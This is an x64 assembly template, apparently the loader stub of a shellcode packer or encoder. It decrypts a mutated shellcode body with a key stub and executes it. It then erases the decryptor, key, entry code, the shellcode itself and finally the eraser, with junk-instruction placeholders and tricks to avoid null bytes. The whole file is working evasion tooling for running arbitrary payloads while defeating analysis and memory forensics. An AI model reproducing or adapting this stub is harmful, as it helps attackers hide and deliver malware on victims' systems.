.code64

entry:
  // save context and prepare the environment
  {{db .SaveContext}}
  push rbx

  // calculate the entry address
  lea rbx, [rip + entry]

  // save arguments for call shellcode
  push rcx
  push rdx
  push r8
  push r9

  // execute core steps
  call recover_shellcode
  call erase_mutator_stub
  call erase_key_stub

  // erase useless functions and entry
 flag_eraser_1:
  lea rcx, [rbx + mini_xor]          {{iji}}
  mov rdx, eraser_stub - mini_xor    {{iji}}
  call eraser_stub                   {{iji}}

  mov rcx, rbx                       {{iji}}
  mov rdx, flag_eraser_1             {{iji}}
  call eraser_stub                   {{iji}}

  // restore arguments for call shellcode
  pop r9                             {{iji}}
  pop r8                             {{iji}}
  pop rdx                            {{iji}}
  pop rcx                            {{iji}}

  // ensure stack is 16 bytes aligned
  push rbp                           {{iji}}
  mov rbp, rsp                       {{iji}}
  mov rax, rbp                       {{iji}}
  and rax, 0x0F                      {{iji}}
  sub rsp, rax                       {{iji}}

  // execute the shellcode
  sub rsp, 0x80                      {{iji}}
  call body                          {{iji}}
  add rsp, 0x80                      {{iji}}

  // restore stack and rbp
  mov rsp, rbp                       {{iji}}
  pop rbp                            {{iji}}

  // save the shellcode return value
  push rax                           {{iji}}

  // erase the shellcode stub
{{if .EraseShellcode}}
  lea rcx, [rbx + body]    {{iji}}
  mov rdx, {{hex .ShellcodeLen}}     {{iji}}
  call eraser_stub                   {{iji}}
{{end}}

  // erase the above instructions
 flag_eraser_2:
  mov rcx, rbx                       {{iji}}
  // prevent appear three 0x00
  xor edx, edx                       {{iji}}
  add dx, flag_eraser_2 + 8          {{iji}}
  call eraser_stub                   {{iji}}

  // erase the eraser stub
  lea rdi, [rbx + eraser_stub]       {{iji}}
  lea rsi, [rbx + key_stub]          {{iji}}
  // prevent appear three 0x00
  xor ecx, ecx                       {{iji}}
  add cx, {{hex .EraserSize}}        {{iji}}
  cld                                {{iji}}
  rep movsb                          {{iji}}

  // restore the shellcode return value
  pop rax                            {{iji}}

  // restore context
  pop rbx                            {{iji}}
  {{db .RestoreContext}}
  ret                                {{iji}}

recover_shellcode:
  lea rcx, [rbx + body]                        {{iji}}
  mov rdx, {{hex .BodySize}}                   {{iji}}
  lea r8,  [rbx + key_stub]                    {{iji}}
  mov r9,  {{hex .KeySize}}                    {{iji}}
  sub rsp, 0x40                                {{iji}}
  call mutator_stub                            {{iji}}
  add rsp, 0x40                                {{iji}}
  ret                                          {{iji}}

erase_mutator_stub:
  lea rcx, [rbx + mutator_stub]                {{iji}}
  mov rdx, {{hex .MutatorSize}}                {{iji}}
  call eraser_stub                             {{iji}}
  ret                                          {{iji}}

erase_key_stub:
  lea rcx, [rbx + key_stub]                    {{iji}}
  mov rdx, {{hex .KeySize}}                    {{iji}}
  call eraser_stub                             {{iji}}
  ret                                          {{iji}}

mutator_stub:
  {{db .MutatorStub}}                          {{iji}}

eraser_stub:
  {{db .EraserStub}}                           {{iji}}

key_stub:
  {{db .KeyStub}}                              {{iji}}

body:
  // mutated shellcode data
